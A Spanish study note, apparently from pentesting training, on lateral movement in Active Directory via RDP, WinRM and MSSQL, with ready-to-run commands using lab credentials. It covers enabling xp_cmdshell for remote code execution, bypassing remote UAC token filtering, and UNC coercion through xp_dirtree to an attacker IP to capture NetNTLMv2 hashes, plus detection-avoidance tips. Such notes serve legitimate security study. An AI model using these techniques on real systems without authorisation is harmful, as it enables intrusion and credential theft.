---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "Con credenciales válidas, ejecutar en otros hosts por RDP, WinRM y MSSQL según la pertenencia a grupos — y los cuatro controles que hoy lo frenan"
Fecha de actualización: 2026-12-29
Nota previa: "[[44b - Playbook de ADCS]]"
Nota siguiente: "[[46 - Movimiento lateral]]"
Area: "[[AD Escalada y movimiento.base|Escalada y movimiento]]"
---

Con credenciales válidas, el siguiente paso suele ser **ejecutar en otros hosts**. AD ofrece varias vías de acceso remoto según a qué grupos pertenezca tu usuario; <mark style="background: #ADCCFFA6;">BloodHound las marca como aristas `CanRDP`, `CanPSRemote` y `SQLAdmin`</mark> — mira ahí antes de probar a ciegas.

# RDP

Pertenecer a `Remote Desktop Users` en un host da escritorio remoto:

```shell-session
$ xfreerdp /u:forend /p:Klmcargo2 /d:inlanefreight.local /v:172.16.5.25
```

Si solo tienes el hash NT (no la contraseña) y eres **admin local** del destino, **Restricted Admin mode** habilita Pass-the-Hash sobre RDP (`/pth:`), detallado en [[46 - Movimiento lateral]].

# WinRM

Pertenecer a `Remote Management Users` da ejecución remota vía WinRM. Desde Linux, <mark style="background: #FFB86CA6;">`evil-winrm` es la herramienta estándar</mark>:

```shell-session
$ evil-winrm -i 172.16.5.25 -u forend -p Klmcargo2
```

Desde Windows, `Enter-PSSession -ComputerName ... -Credential ...`. Ojo: WinRM sufre el [[48 - El problema Double Hop de Kerberos|problema del double hop]].

# MSSQL

Si tu usuario es `sysadmin` en un SQL Server (<mark style="background: #FFB8EBA6;">frecuente para cuentas de servicio</mark>), `xp_cmdshell` da <mark style="background: #FF5582A6;">RCE como la cuenta de servicio</mark>:

```shell-session
$ mssqlclient.py inlanefreight.local/forend:Klmcargo2@172.16.5.25 -windows-auth
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
```

`PowerUpSQL` (Windows) enumera instancias y derechos `SQLAdmin`; `nxc mssql` hace lo propio desde Linux. La enumeración del servicio está en [[12 - MSSQL]] (footprinting); el ataque a MSSQL en AD —`EXECUTE AS`, enlaces de servidor encadenados, coerción por UNC— en [[53 - MSSQL en Active Directory]].

> [!important]+ Esto es acceso por pertenencia a grupo, no todo el movimiento lateral
> RDP/WinRM/SQLAdmin te dan ejecución **porque un grupo te la concede**. Cuando además tienes **admin local** sobre un host (por PtH, LAPS, reutilización de credenciales…), se abre el abanico completo de ejecución remota —PsExec, WMI, DCOM, tareas y servicios— con su perfil de ruido y sus *logon types*. Eso tiene nota propia: [[46 - Movimiento lateral]].

# Lo que te va a frenar en 2026

Tener la arista en el grafo no significa que el acceso funcione. Cuatro controles que ya son defecto o están muy extendidos, y qué hacer con cada uno:

| Control | Qué rompe | Salida |
| --- | --- | --- |
| **NLA** en RDP | Conexión sin credenciales válidas por adelantado | Ninguna: necesitas credencial válida, y es lo normal |
| **Remote Credential Guard** | Robar credenciales desde la sesión RDP | Usa el acceso para ejecutar, no para cosechar |
| **Token filtering de UAC remoto** | <mark style="background: #FF5582A6;">Tu admin local **no** es admin por red</mark> | Usa la cuenta `Administrator` (RID 500) o `LocalAccountTokenFilterPolicy` |
| **Restricted Admin deshabilitado** | Pass-the-Hash sobre RDP | Vía WinRM/SMB con el hash en vez de RDP |

<mark style="background: #FFB86CA6;">El tercero es el que más desconcierta</mark> y conviene tenerlo claro antes de concluir que unas credenciales "no sirven": una cuenta local que **sí** es administradora del equipo recibe, al autenticarse **por red**, un token filtrado sin los privilegios de administrador. El efecto es un *Access Denied* con credenciales correctas y pertenencia correcta. La excepción documentada es la cuenta integrada con **RID 500**, que no se filtra — de ahí que en un parque con contraseña de `Administrator` local reutilizada esa cuenta valga y las demás no.

> [!warning]+ `xp_cmdshell` deshabilitado no es el final
> Si `enable_xp_cmdshell` falla, quedan vías que no tocan esa opción: `EXECUTE AS` para suplantar a otro principal de SQL, los **enlaces de servidor** encadenados —que te llevan a otra instancia, a veces con más privilegio— y la **coerción por UNC** (`xp_dirtree \\tu-ip\x`), que no da ejecución pero sí el hash NetNTLMv2 de la cuenta de servicio para relayear o crackear. <mark style="background: #8000E1A6;">La coerción por UNC es además la más silenciosa de las tres</mark>: no activa nada, solo pide un fichero. Todo el detalle en [[53 - MSSQL en Active Directory]].

> [!success]+ Empieza por el grafo
> Antes de probar accesos, la *query* de BloodHound *"Find Computers where Domain Users can RDP"* o las aristas `CanPSRemote`/`SQLAdmin` te dicen exactamente dónde tienes ejecución con las credenciales actuales. Menos ruido, cero adivinar.

> [!warning]+ Huella
> El acceso legítimo también deja rastro: `4624` (logon tipo 10 por RDP, tipo 3 por WinRM), el log operacional de WinRM y, sobre todo, **activar `xp_cmdshell`** (deshabilitado por defecto desde SQL Server 2005) es un evento de alta fidelidad que audita cualquier SIEM. Usa cuentas ya validadas en el grafo y evita `xp_cmdshell` si hay otra vía. Ver [[66 - Detección y evasión en AD]].

> [!info]+ El procedimiento completo
> El procedimiento completo —elegir método por huella, diagnosticar el double hop y cosechar en cada salto— está en [[50b - Playbook de escalada y movimiento lateral]].
